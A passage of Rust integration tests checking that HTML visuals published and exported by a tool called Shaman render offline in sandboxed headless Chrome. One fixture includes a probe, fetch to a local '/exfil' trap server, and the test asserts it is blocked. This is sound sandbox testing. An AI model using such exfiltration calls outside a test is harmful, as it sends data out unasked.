        "expected KaTeX display formula rendered: {:?}",
        katex_vp.console
    );
    let fonts_line = katex_vp
        .console
        .iter()
        .find(|e| e.text.starts_with("katex-loaded-fonts="))
        .unwrap_or_else(|| {
            panic!(
                "missing katex-loaded-fonts in console: {:?}",
                katex_vp.console
            )
        });
    assert!(
        fonts_line.text.contains("KaTeX_Main")
            && fonts_line.text.contains("KaTeX_Math")
            && fonts_line.text.contains("KaTeX_AMS"),
        "expected real bundled KaTeX WOFF2 font faces loaded, got: {}",
        fonts_line.text
    );
    let katex_img = image::load_from_memory(&katex_vp.png)
        .expect("decode KaTeX PNG")
        .to_rgba8();
    assert!(
        katex_img
            .pixels()
            .any(|p| p.0[0] < 40 && p.0[1] < 40 && p.0[2] < 60),
        "expected dark typeset math glyph pixels in KaTeX PNG"
    );

    // 6. Real-browser offline replay of a STORED multi-library published visual (KaTeX CSS +
    //    20 WOFF2 fonts + Three.js ES modules + D3 + Lucide + Motion) fetched from an upgraded
    //    Server v2 whose catalog no longer ships those versions.
    let combined_html = r##"<!doctype html>
<html>
<head>
  <link rel="stylesheet" href="shaman-lib://katex/katex.min.css">
  <style>
    body { margin: 0; padding: 16px; background: #ffffff; color: #0f172a; font-family: sans-serif; }
    #badge { display: inline-block; padding: 6px 12px; background: #16a34a; color: #fff; border-radius: 6px; }
  </style>
</head>
<body>
  <div id="badge">Synced</div>
  <i data-lucide="check-circle-2" style="width:28px; height:28px; color:#16a34a;"></i>
  <div id="eq">$$\nabla \cdot E = \frac{\rho}{\varepsilon_0}$$</div>
  <svg id="bars" width="160" height="40"></svg>
  <canvas id="orb" width="80" height="40"></canvas>
  <script src="shaman-lib://motion"></script>
  <script src="shaman-lib://d3"></script>
  <script src="shaman-lib://lucide"></script>
  <script type="importmap">
  {
    "imports": {
      "three": "shaman-lib://three",
      "three/addons/": "./libs/three/addons/"
    }
  }
  </script>
  <script type="module">
    import * as THREE from 'three';
    import { OrbitControls } from 'three/addons/controls/OrbitControls.js';
    import renderMathInElement from 'shaman-lib://katex/contrib/auto-render.mjs';
    window.Motion.animate('#badge', { opacity: [0.2, 1] }, { duration: 0.25 });
    window.d3.select('#bars').append('rect').attr('width', 120).attr('height', 30).attr('fill', '#2563eb');
    window.lucide.createIcons();
    const cam = new THREE.PerspectiveCamera(45, 2, 0.1, 100);
    cam.position.set(0, 0, 5);
    const controls = new OrbitControls(cam, document.getElementById('orb'));
    controls.update();
    renderMathInElement(document.getElementById('eq'));
    await document.fonts.ready;
    const loadedFonts = Array.from(document.fonts).filter(f => f.status === 'loaded' && f.family.startsWith('KaTeX_')).length;
    console.log('replay-all-ok=' + Boolean(window.Motion && window.d3 && window.lucide && THREE.REVISION && typeof OrbitControls === 'function' && document.querySelectorAll('.katex-display').length === 1) + ',fonts=' + loadedFonts);
    window.shaman.ready();
  </script>
</body>
</html>"##;

    let state_dir = tempfile::tempdir().expect("smoke state dir");
    let workspace = tempfile::tempdir().expect("smoke workspace");
    let channel = "smoke-all-five-libs-replay";
    let smoke_models = || {
        vec![shaman::protocol::ModelDescriptor {
            provider: shaman::protocol::ProviderId::new("claude"),
            id: shaman::protocol::ModelId::new("claude-sonnet-4-5"),
            display_name: "Claude Sonnet 4.5".to_owned(),
            description: String::new(),
            is_default: true,
            availability: shaman::protocol::ModelAvailability::Available,
            options: Vec::new(),
            details: Default::default(),
        }]
    };

    let (claude_rt1, mut claude1) = crate::support::provider::ControlledProvider::with_provider(
        shaman::protocol::ProviderId::new("claude"),
        smoke_models(),
    );
    let timings1 = shaman::server::ServerTimings {
        visual_preview_runner: Some(shaman::server::SharedVisualPreviewRunner(Arc::new(
            runner.clone(),
        ))),
        ..Default::default()
    };
    let config1 = shaman::server::ServerConfig::new(state_dir.path(), channel)
        .expect("server v1 config")
        .with_home_dir(crate::support::own_home(state_dir.path()));
    let server1 = crate::support::enabled_server::spawn_with_source_control(
        config1,
        vec![claude_rt1],
        timings1,
        Arc::new(shaman::source_control::GitSourceControl::default()),
    )
    .await
    .expect("spawn server v1");
    let desc1 = server1.descriptor().clone();

    let selection = smoke_models()[0].default_agent_selection();
    let http = crate::support::loopback_client();
    let create_resp: shaman::protocol::SessionSnapshot = http
        .post(format!("{}/v1/sessions", desc1.base_url))
        .bearer_auth(&desc1.token)
        .json(&shaman::protocol::CreateSessionRequest {
            linked_issues: Vec::new(),
            linked_pull_requests: Vec::new(),
            session_id: None,
            preparation_id: None,
            agent_selection: Some(selection.clone()),
            execution_directory: shaman::protocol::ExecutionDirectory {
                path: workspace.path().to_owned(),
            },
            prompt: shaman::protocol::InitialPrompt {
                id: shaman::protocol::PromptId::new(),
                text: "Publish combined five-library visual".to_owned(),
                references: Vec::new(),
                skill_invocations: Vec::new(),
                attachments: Vec::new(),
            },
            approval_posture: None,
        })
        .send()
        .await
        .expect("create smoke session")
        .json()
        .await
        .expect("parse smoke session");
    let session_id = create_resp.session.id;

    let start1 = tokio::time::timeout(crate::support::PROGRESS_DEADLINE, claude1.next_start())
        .await
        .expect("smoke session starts");
    let handoff1 = start1.broker().expect("broker handoff").clone();
    let mut prov1 = start1.succeed(shaman::protocol::AgentIdentity {
        agent: shaman::protocol::AgentId::new("claude-agent"),
        selection,
    });
    tokio::time::timeout(crate::support::PROGRESS_DEADLINE, prov1.next_turn())
        .await
        .expect("smoke turn starts")
        .succeed();

    let mut mcp1 = crate::support::broker::McpClient::handed(&handoff1);
    mcp1.initialize().await;
    let pv_res = mcp1
        .call_tool(
            shaman::protocol::PREVIEW_VISUAL_TOOL,
            serde_json::json!({ "html": combined_html }),
        )
        .await;
    assert_ne!(
        pv_res["isError"],
        serde_json::json!(true),
        "combined five-library preview must succeed: {pv_res}"
    );
    let preview_id = pv_res["structuredContent"]["preview_id"]
        .as_str()
        .expect("preview_id")
        .to_owned();
    let pub_res = mcp1
        .call_tool(
            shaman::protocol::PUBLISH_VISUAL_TOOL,
            serde_json::json!({
                "preview_id": preview_id,
                "title": "Combined Visual Suite",
                "description": "Published visual binding Motion, D3, Lucide, Three.js, and KaTeX offline.",
            }),
        )
        .await;
    let published: shaman::protocol::PublishVisualResult =
        serde_json::from_value(pub_res["structuredContent"].clone())
            .expect("parse PublishVisualResult");
    server1.shutdown().await.expect("shut down server v1");

    // Start Server v2 with an unrelated catalog (proving replay uses ONLY stored bindings!).
    let upgraded_catalog = shaman::visual_preview::BundledLibraryCatalog::single_script_library(
        "chart.js",
        "Chart.js",
        "9.9.9",
        "chart.umd.min.js",
        b"globalThis.Chart = { version: '9.9.9' };".to_vec(),
        b"MIT License (9.9.9)".to_vec(),
    )
    .expect("build unrelated catalog");
    let (claude_rt2, _claude2) = crate::support::provider::ControlledProvider::with_provider(
        shaman::protocol::ProviderId::new("claude"),
        smoke_models(),
    );
    let timings2 = shaman::server::ServerTimings {
        visual_preview_runner: Some(shaman::server::SharedVisualPreviewRunner(Arc::new(
            runner.clone(),
        ))),
        visual_libraries: Some(upgraded_catalog),
        ..Default::default()
    };
    let config2 = shaman::server::ServerConfig::new(state_dir.path(), channel)
        .expect("server v2 config")
        .with_home_dir(crate::support::own_home(state_dir.path()));
    let server2 = crate::support::enabled_server::spawn_with_source_control(
        config2,
        vec![claude_rt2],
        timings2,
        Arc::new(shaman::source_control::GitSourceControl::default()),
    )
    .await
    .expect("spawn server v2");

    let client_cfg = shaman_managed_client::ManagedClientConfig::new(state_dir.path(), channel)
        .expect("managed client config");
    let shaman_managed_client::Attachment::Attached(attached, _) =
        shaman_managed_client::ManagedClient::attach_if_running(client_cfg)
            .await
            .expect("attach to server v2")
    else {
        panic!("expected server v2 to attach");
    };
    let commands = attached.session_commands();
    let stored_summary = commands
        .fetch_visual_summary(session_id, &published.visual_id)
        .await
        .expect("fetch stored summary");
    let (_doc_mime, stored_doc_bytes) = commands
        .fetch_visual_document(session_id, &published.visual_id)
        .await
        .expect("fetch stored document");
    let stored_doc_html = String::from_utf8(stored_doc_bytes).expect("UTF-8 HTML");

    let mut replayed_assets = Vec::new();
    for binding in &stored_summary.assets {
        let (mime, bytes) = commands
            .fetch_visual_asset(session_id, &published.visual_id, &binding.content_hash)
            .await
            .expect("fetch stored bound asset");
        let kind = if mime == shaman::visual_preview::BUNDLED_LICENSE_MIME_TYPE {
            shaman::visual_preview::CapturedAssetKind::BundledLibraryLicense
        } else {
            shaman::visual_preview::CapturedAssetKind::BundledLibraryRuntime
        };
        replayed_assets.push(shaman::visual_preview::CapturedVisualAsset {
            key: binding.key.clone(),
            content_hash: binding.content_hash.clone(),
            mime_type: mime,
            bytes: bytes::Bytes::from(bytes),
            kind,
        });
    }

    let replay_res = runner
        .render(
            &PreviewRequest::single(
                stored_doc_html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                replayed_assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("offline replay of stored five-library visual renders in real Chrome");
    let replay_vp = &replay_res.viewports[0];
    assert!(
        replay_vp.exceptions.is_empty()
            && replay_vp.blocked_resources.is_empty()
            && replay_vp.missing_resources.is_empty(),
        "offline replay of stored five-library visual must succeed cleanly: {:?}",
        (
            &replay_vp.exceptions,
            &replay_vp.blocked_resources,
            &replay_vp.missing_resources
        )
    );
    assert!(
        replay_vp
            .console
            .iter()
            .any(|e| e.text.starts_with("replay-all-ok=true,fonts=")
                && !e.text.ends_with(",fonts=0")),
        "expected all 5 libraries and KaTeX fonts active during offline replay: {:?}",
        replay_vp.console
    );

    server2.shutdown().await.expect("shut down server v2");
    trap_task.abort();
    assert_eq!(
        trap_hits.load(Ordering::SeqCst),
        0,
        "all five bundled libraries must preview and replay offline with zero network requests"
    );
}

#[tokio::test]
#[ignore = "opens exported standalone HTML via file:// in real sandboxed Chrome Headless Shell to verify offline runtime, all bundled libraries, light/dark preference, and sandbox isolation; set SHAMAN_PREVIEW_BROWSER_SMOKE=1"]
async fn real_browser_opens_exported_standalone_html_offline_in_sandboxed_iframe() {
    use futures_util::{SinkExt as _, StreamExt as _};
    use tokio::io::{AsyncBufReadExt as _, BufReader};
    use tokio_tungstenite::tungstenite::Message as WsMessage;

    if !gate_enabled() {
        eprintln!("skipping visual_preview_smoke: set {GATE}=1 to run");
        return;
    }

    let (_temp_dir, manager) = ensure_real_browser().await;
    let runner = RealVisualPreviewRunner::new(manager.clone());

    let trap_hits = Arc::new(AtomicUsize::new(0));
    let trap_hits_route = Arc::clone(&trap_hits);
    let trap_app = Router::new().fallback(any(move || {
        let hits = Arc::clone(&trap_hits_route);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            "EXFILTRATED"
        }
    }));
    let trap_listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind trap listener");
    let trap_addr = trap_listener.local_addr().expect("trap addr");
    let trap_task = tokio::spawn(async move { axum::serve(trap_listener, trap_app).await });

    let state_dir = tempfile::tempdir().expect("smoke export state dir");
    let workspace = tempfile::tempdir().expect("smoke export workspace");
    let channel = "smoke-standalone-export";

    // Write a local PNG image + file-backed HTML using all 6 bundled libraries + image + runtime.
    let mut png_bytes = Vec::new();
    let img = image::RgbaImage::from_pixel(12, 12, image::Rgba([0x25, 0x63, 0xeb, 0xff]));
    image::DynamicImage::ImageRgba8(img)
        .write_to(
            &mut std::io::Cursor::new(&mut png_bytes),
            image::ImageFormat::Png,
        )
        .expect("encode fixture PNG");
    let png_path = workspace.path().join("badge.png");
    let html_path = workspace.path().join("export-suite.html");
    std::fs::write(&png_path, &png_bytes).expect("write badge.png");

    let source_html = format!(
        r##"<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <link rel="stylesheet" href="shaman-lib://katex/katex.min.css">
  <style>
    body {{ margin: 0; padding: 16px; background: var(--shaman-bg); color: var(--shaman-fg); font-family: sans-serif; }}
    @media (prefers-color-scheme: dark) {{ #theme-probe {{ color: rgb(250, 204, 21); }} }}
  </style>
</head>
<body>
  <div id="theme-probe">Standalone Visual</div>
  <img id="badge" src="./badge.png" alt="Badge">
  <i data-lucide="sparkles" style="width:24px; height:24px;"></i>
  <canvas id="chart" width="240" height="80"></canvas>
  <svg id="d3-bars" width="140" height="32"></svg>
  <canvas id="orb" width="80" height="40"></canvas>
  <div id="eq">$$E = mc^2$$</div>
  <script src="shaman-lib://chart.js"></script>
  <script src="shaman-lib://motion"></script>
  <script src="shaman-lib://d3"></script>
  <script src="shaman-lib://lucide"></script>
  <script type="importmap">
  {{
    "imports": {{
      "three": "shaman-lib://three",
      "three/addons/": "./libs/three/addons/"
    }}
  }}
  </script>
  <script type="module">
    import * as THREE from 'three';
    import {{ OrbitControls }} from 'three/addons/controls/OrbitControls.js';
    import renderMathInElement from 'shaman-lib://katex/contrib/auto-render.mjs';

    new window.Chart(document.getElementById('chart').getContext('2d'), {{
      type: 'bar',
      data: {{ labels: ['A', 'B'], datasets: [{{ label: 'ms', data: [12, 28] }}] }},
      options: {{ animation: false, responsive: false }}
    }});
    window.Motion.animate('#theme-probe', {{ opacity: [0.5, 1] }}, {{ duration: 0.15 }});
    window.d3.select('#d3-bars').append('rect').attr('width', 96).attr('height', 24).attr('fill', '#16a34a');
    window.lucide.createIcons();
    const cam = new THREE.PerspectiveCamera(45, 2, 0.1, 100);
    cam.position.set(0, 0, 5);
    const controls = new OrbitControls(cam, document.getElementById('orb'));
    controls.update();
    renderMathInElement(document.getElementById('eq'));
    await document.fonts.ready;

    let storageBlocked = false;
    try {{ localStorage.setItem('k', 'v'); }} catch (e) {{ storageBlocked = true; }}
    let parentBlocked = false;
    try {{ void window.parent.document.title; }} catch (e) {{ parentBlocked = true; }}
    let fetchBlocked = false;
    try {{ await fetch('http://{trap_addr}/exfil'); }} catch (e) {{ fetchBlocked = true; }}

    const badge = document.getElementById('badge');
    const loadedKatexFonts = Array.from(document.fonts).filter(f => f.status === 'loaded' && f.family.startsWith('KaTeX_')).length;
    window.__exportReport = {{
      origin: window.origin,
      isPreview: window.shaman.isPreview,
      appearance: window.shaman.appearance,
      storageBlocked,
      parentBlocked,
      fetchBlocked,
      imageLoaded: badge.complete && badge.naturalWidth === 12,
      hasChart: typeof window.Chart === 'function',
      hasMotion: typeof window.Motion?.animate === 'function',
      hasD3: typeof window.d3?.select === 'function',
      hasLucide: document.querySelectorAll('svg.lucide').length >= 1,
      hasThree: Boolean(THREE.REVISION && typeof OrbitControls === 'function'),
      hasKatex: document.querySelectorAll('.katex-display').length === 1,
      loadedKatexFonts,
    }};
    window.shaman.ready();
  </script>
</body>
</html>"##
    );
    std::fs::write(&html_path, &source_html).expect("write export-suite.html");

    let smoke_models = || {
        vec![shaman::protocol::ModelDescriptor {
            provider: shaman::protocol::ProviderId::new("claude"),
            id: shaman::protocol::ModelId::new("claude-sonnet-4-5"),
            display_name: "Claude Sonnet 4.5".to_owned(),
            description: String::new(),
            is_default: true,
            availability: shaman::protocol::ModelAvailability::Available,
            options: Vec::new(),
            details: Default::default(),
        }]
    };
    let (claude_rt, mut claude) = crate::support::provider::ControlledProvider::with_provider(
        shaman::protocol::ProviderId::new("claude"),
        smoke_models(),
    );
    let timings = shaman::server::ServerTimings {
        visual_preview_runner: Some(shaman::server::SharedVisualPreviewRunner(Arc::new(runner))),
        // Every library at once, while the other smoke tests run browsers of their own: a slow
        // machine takes longer over it than a reader is kept waiting.
        visual_preview: shaman::visual_preview::VisualPreviewConfig {
            timeout: std::time::Duration::from_secs(90),
            ..Default::default()
        },
        ..Default::default()
    };
    let config = shaman::server::ServerConfig::new(state_dir.path(), channel)
        .expect("server config")
        .with_home_dir(crate::support::own_home(state_dir.path()));
    let server = crate::support::enabled_server::spawn_with_source_control(
        config,
        vec![claude_rt],
        timings,
        Arc::new(shaman::source_control::GitSourceControl::default()),
    )
    .await
    .expect("spawn server");
    let desc = server.descriptor().clone();

    let selection = smoke_models()[0].default_agent_selection();
    let http = crate::support::loopback_client();
    let create_resp: shaman::protocol::SessionSnapshot = http
        .post(format!("{}/v1/sessions", desc.base_url))
        .bearer_auth(&desc.token)
        .json(&shaman::protocol::CreateSessionRequest {
            linked_issues: Vec::new(),
            linked_pull_requests: Vec::new(),
            session_id: None,
            preparation_id: None,
            agent_selection: Some(selection.clone()),
            execution_directory: shaman::protocol::ExecutionDirectory {
                path: workspace.path().to_owned(),
            },
            prompt: shaman::protocol::InitialPrompt {
                id: shaman::protocol::PromptId::new(),
                text: "Publish and export standalone HTML".to_owned(),
                references: Vec::new(),
                skill_invocations: Vec::new(),
                attachments: Vec::new(),
            },
            approval_posture: None,
        })
        .send()
        .await
        .expect("create session")
        .json()
        .await
        .expect("parse session");
    let _session_id = create_resp.session.id;

    let start = tokio::time::timeout(crate::support::PROGRESS_DEADLINE, claude.next_start())
        .await
        .expect("session starts");
    let handoff = start.broker().expect("broker handoff").clone();
    let mut prov = start.succeed(shaman::protocol::AgentIdentity {
        agent: shaman::protocol::AgentId::new("claude-agent"),
        selection,
    });
    tokio::time::timeout(crate::support::PROGRESS_DEADLINE, prov.next_turn())
        .await
        .expect("turn starts")
        .succeed();

    let mut mcp = crate::support::broker::McpClient::handed(&handoff);
    mcp.initialize().await;
    let pv_res = mcp
        .call_tool(
            shaman::protocol::PREVIEW_VISUAL_TOOL,
            serde_json::json!({ "file_path": html_path.to_string_lossy() }),
        )
        .await;
    assert_ne!(pv_res["isError"], serde_json::json!(true), "{pv_res}");
    let preview_id = pv_res["structuredContent"]["preview_id"]
        .as_str()
        .expect("preview_id")
        .to_owned();
    let pub_res = mcp
        .call_tool(
            shaman::protocol::PUBLISH_VISUAL_TOOL,
            serde_json::json!({
                "preview_id": preview_id,
                "title": "Standalone Export Suite",
                "description": "Verifies offline standalone HTML export in a real browser.",
            }),
        )
        .await;
    let published: shaman::protocol::PublishVisualResult =
        serde_json::from_value(pub_res["structuredContent"].clone())
            .expect("parse PublishVisualResult");
    let exp_res = mcp
        .call_tool(
            shaman::protocol::EXPORT_VISUAL_TOOL,
            serde_json::json!({ "visual_id": published.visual_id.as_str() }),
        )
        .await;
    let exported: shaman::protocol::ExportVisualResult =
        serde_json::from_value(exp_res["structuredContent"].clone())
            .expect("parse ExportVisualResult");

    // Copy the exported HTML out to an independent location, delete all original
    // source files AND shut down the Shaman server completely!
    let standalone_dir = tempfile::tempdir().expect("standalone output dir");
    let standalone_path = standalone_dir.path().join(&exported.suggested_filename);
    std::fs::copy(&exported.prepared_path, &standalone_path).expect("copy standalone export");
    std::fs::remove_file(&html_path).expect("delete source html");
    std::fs::remove_file(&png_path).expect("delete source png");
    server.shutdown().await.expect("shut down server");

    // Launch real sandboxed Chrome Headless Shell offline and open `file://.../standalone.html`.
    let installed = manager.installed().expect("inspect installed browser");
    let shaman::preview_browser::InstalledState::Ready(installation) = installed else {
        panic!("expected installed Chrome Headless Shell");
    };
    let user_data = tempfile::tempdir().expect("browser user data dir");
    let mut cmd = tokio::process::Command::new(&installation.executable_path);
    cmd.args(shaman::visual_preview::isolated_preview_args(
        user_data.path(),
        900,
    ));
    cmd.stdout(std::process::Stdio::null());
    cmd.stderr(std::process::Stdio::piped());
    let mut child = cmd.spawn().expect("spawn Chrome Headless Shell");
    let stderr = child.stderr.take().expect("stderr");
    let mut lines = BufReader::new(stderr).lines();
    let ws_url = tokio::time::timeout(Duration::from_secs(15), async {
        while let Ok(Some(line)) = lines.next_line().await {
            if let Some(idx) = line.find("ws://") {
                return line[idx..].trim().to_owned();
            }
        }
        panic!("Chrome Headless Shell exited before printing DevTools ws URL");
    })
    .await
    .expect("wait for DevTools URL");

    let (mut ws, _) = tokio_tungstenite::connect_async(&ws_url)
        .await
        .expect("connect CDP browser websocket");
    let mut next_id: u64 = 1;
    let send_cdp =
        |id: &mut u64, method: &str, params: serde_json::Value, session: Option<&str>| {
            let cur = *id;
            *id += 1;
            let mut msg = serde_json::json!({ "id": cur, "method": method, "params": params });
            if let Some(sid) = session {
                msg["sessionId"] = serde_json::json!(sid);
            }
            (cur, msg.to_string())
        };
    let mut buffered_events: Vec<serde_json::Value> = Vec::new();
    let recv_reply = async |ws: &mut tokio_tungstenite::WebSocketStream<
        tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>,
    >,
                            buffered: &mut Vec<serde_json::Value>,
                            target_id: u64|
           -> serde_json::Value {
        while let Some(Ok(WsMessage::Text(text))) = ws.next().await {
            let v: serde_json::Value = serde_json::from_str(&text).expect("CDP JSON");
            if v["id"].as_u64() == Some(target_id) {
                return v;
            }
            buffered.push(v);
        }
        panic!("CDP websocket closed waiting for id {target_id}");
    };

    let file_url = reqwest::Url::from_file_path(&standalone_path)
        .expect("convert standalone path to file:// URL")
        .to_string();
    let (id, payload) = send_cdp(
        &mut next_id,
        "Target.createTarget",
        serde_json::json!({ "url": "about:blank" }),
        None,
    );
    ws.send(WsMessage::Text(payload.into())).await.unwrap();
    let target_id = recv_reply(&mut ws, &mut buffered_events, id).await["result"]["targetId"]
        .as_str()
        .expect("targetId")
        .to_owned();

    let (id, payload) = send_cdp(
        &mut next_id,
        "Target.attachToTarget",
        serde_json::json!({ "targetId": target_id, "flatten": true }),
        None,
    );
    ws.send(WsMessage::Text(payload.into())).await.unwrap();
    let cdp_session = recv_reply(&mut ws, &mut buffered_events, id).await["result"]["sessionId"]
        .as_str()
        .expect("sessionId")
        .to_owned();

    for method in ["Page.enable", "Runtime.enable", "Log.enable"] {
        let (id, payload) = send_cdp(
            &mut next_id,
            method,
            serde_json::json!({}),
            Some(&cdp_session),
        );
        ws.send(WsMessage::Text(payload.into())).await.unwrap();
        let _ = recv_reply(&mut ws, &mut buffered_events, id).await;
    }

    let (id, payload) = send_cdp(
        &mut next_id,
        "Target.setAutoAttach",
        serde_json::json!({
            "autoAttach": true,
            "waitForDebuggerOnStart": false,
            "flatten": true
        }),
        Some(&cdp_session),
    );
    ws.send(WsMessage::Text(payload.into())).await.unwrap();
    let _ = recv_reply(&mut ws, &mut buffered_events, id).await;

    // Emulate dark color scheme before loading `file://.../standalone.html`.
    let (id, payload) = send_cdp(
        &mut next_id,
        "Emulation.setEmulatedMedia",
        serde_json::json!({ "features": [{ "name": "prefers-color-scheme", "value": "dark" }] }),
        Some(&cdp_session),
    );
    ws.send(WsMessage::Text(payload.into())).await.unwrap();
    let _ = recv_reply(&mut ws, &mut buffered_events, id).await;

    let (id, payload) = send_cdp(
        &mut next_id,
        "Page.navigate",
        serde_json::json!({ "url": file_url }),
        Some(&cdp_session),
    );
    ws.send(WsMessage::Text(payload.into())).await.unwrap();
    let nav_reply = recv_reply(&mut ws, &mut buffered_events, id).await;
    let main_frame_id = nav_reply["result"]["frameId"]
        .as_str()
        .unwrap_or("")
        .to_owned();

    // Wait for the sandboxed `srcdoc` child execution context to populate `window.__exportReport`.
    let mut iframe_target: Option<(String, i64)> = None;
    let mut all_contexts: Vec<serde_json::Value> = Vec::new();
    let mut logs: Vec<String> = Vec::new();
    let mut exceptions: Vec<String> = Vec::new();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(15);
    let report = loop {
        assert!(
            tokio::time::Instant::now() < deadline,
            "timed out waiting for standalone iframe __exportReport; main_frame={main_frame_id}; contexts={all_contexts:?}; logs={logs:?}; exceptions={exceptions:?}"
        );
        // Drain pending events briefly to capture child frame execution contexts / OOPIFs.
        while let Ok(Some(Ok(WsMessage::Text(text)))) =
            tokio::time::timeout(Duration::from_millis(80), ws.next()).await
        {
            buffered_events.push(serde_json::from_str(&text).expect("CDP JSON"));
        }
        for v in std::mem::take(&mut buffered_events) {
            match v["method"].as_str() {
                Some("Target.attachedToTarget") => {
                    if let Some(child_sid) = v["params"]["sessionId"].as_str() {
                        for method in ["Runtime.enable", "Log.enable"] {
                            let (id, payload) = send_cdp(
                                &mut next_id,
                                method,
                                serde_json::json!({}),
                                Some(child_sid),
                            );
                            ws.send(WsMessage::Text(payload.into())).await.unwrap();
                            let _ = recv_reply(&mut ws, &mut buffered_events, id).await;
                        }
                        let (id, payload) = send_cdp(
                            &mut next_id,
                            "Emulation.setEmulatedMedia",
                            serde_json::json!({
                                "features": [{ "name": "prefers-color-scheme", "value": "dark" }]
                            }),
                            Some(child_sid),
                        );
                        ws.send(WsMessage::Text(payload.into())).await.unwrap();
                        let _ = recv_reply(&mut ws, &mut buffered_events, id).await;
                    }
                }
                Some("Runtime.executionContextCreated") => {
                    let ctx = v["params"]["context"].clone();
                    let sid = v["sessionId"].as_str().unwrap_or(&cdp_session).to_owned();
                    let is_default = ctx["auxData"]["isDefault"].as_bool() == Some(true);
                    let frame_id = ctx["auxData"]["frameId"].as_str().unwrap_or("");
                    all_contexts.push(serde_json::json!({ "sessionId": sid, "context": ctx }));
                    if is_default
                        && (sid != cdp_session
                            || (!frame_id.is_empty() && frame_id != main_frame_id))
                        && let Some(ctx_id) = ctx["id"].as_i64()
                    {
                        iframe_target = Some((sid, ctx_id));
                    }
                }
                Some("Runtime.exceptionThrown") => {
                    exceptions.push(v["params"].to_string());
                }
                Some("Runtime.consoleAPICalled") | Some("Log.entryAdded") => {
                    logs.push(v["params"].to_string());
                }
                _ => {}
            }
        }
        if let Some((ref target_sid, ctx_id)) = iframe_target {
            let (id, payload) = send_cdp(
                &mut next_id,
                "Runtime.evaluate",
                serde_json::json!({
                    "contextId": ctx_id,
                    "expression": "window.__exportReport ? JSON.stringify(window.__exportReport) : null",
                    "returnByValue": true
                }),
                Some(target_sid),
            );
            ws.send(WsMessage::Text(payload.into())).await.unwrap();
            let reply = recv_reply(&mut ws, &mut buffered_events, id).await;
            if let Some(raw) = reply["result"]["result"]["value"].as_str() {
                break serde_json::from_str::<serde_json::Value>(raw).expect("parse report JSON");
            }
        }
    };

    assert!(
        exceptions.is_empty(),
        "standalone export must run without uncaught exceptions: {exceptions:?}; logs={logs:?}"
    );
    assert_eq!(report["origin"], "null");
    assert_eq!(report["isPreview"], false);
    assert_eq!(report["appearance"], "dark");
    assert_eq!(report["storageBlocked"], true);
    assert_eq!(report["parentBlocked"], true);
    assert_eq!(report["fetchBlocked"], true);
    assert_eq!(report["imageLoaded"], true);
    assert_eq!(report["hasChart"], true);
    assert_eq!(report["hasMotion"], true);
    assert_eq!(report["hasD3"], true);
    assert_eq!(report["hasLucide"], true);
    assert_eq!(report["hasThree"], true);
    assert_eq!(report["hasKatex"], true);
    assert!(
        report["loadedKatexFonts"].as_u64().unwrap_or(0) > 0,
        "expected bundled KaTeX WOFF2 fonts to load offline: {report}"
    );

    // Switch browser color scheme to light and verify `window.shaman.appearance` updates dynamically!
    let (iframe_sid, iframe_ctx) = iframe_target.expect("iframe context");
    for sid in [&cdp_session, &iframe_sid] {
        let (id, payload) = send_cdp(
            &mut next_id,
            "Emulation.setEmulatedMedia",
            serde_json::json!({ "features": [{ "name": "prefers-color-scheme", "value": "light" }] }),
            Some(sid),
        );
        ws.send(WsMessage::Text(payload.into())).await.unwrap();
        let _ = recv_reply(&mut ws, &mut buffered_events, id).await;
    }

    let (id, payload) = send_cdp(
        &mut next_id,
        "Runtime.evaluate",
        serde_json::json!({
            "contextId": iframe_ctx,
            "expression": "window.shaman.appearance",
            "returnByValue": true
        }),
        Some(&iframe_sid),
    );
    ws.send(WsMessage::Text(payload.into())).await.unwrap();
    let light_appearance = recv_reply(&mut ws, &mut buffered_events, id).await["result"]["result"]
        ["value"]
        .as_str()
        .unwrap_or("")
        .to_owned();
    assert_eq!(light_appearance, "light");

    let _ = child.kill().await;
    trap_task.abort();
    assert_eq!(
        trap_hits.load(Ordering::SeqCst),
        0,
        "standalone HTML file must make zero network requests when opened offline"
    );
}
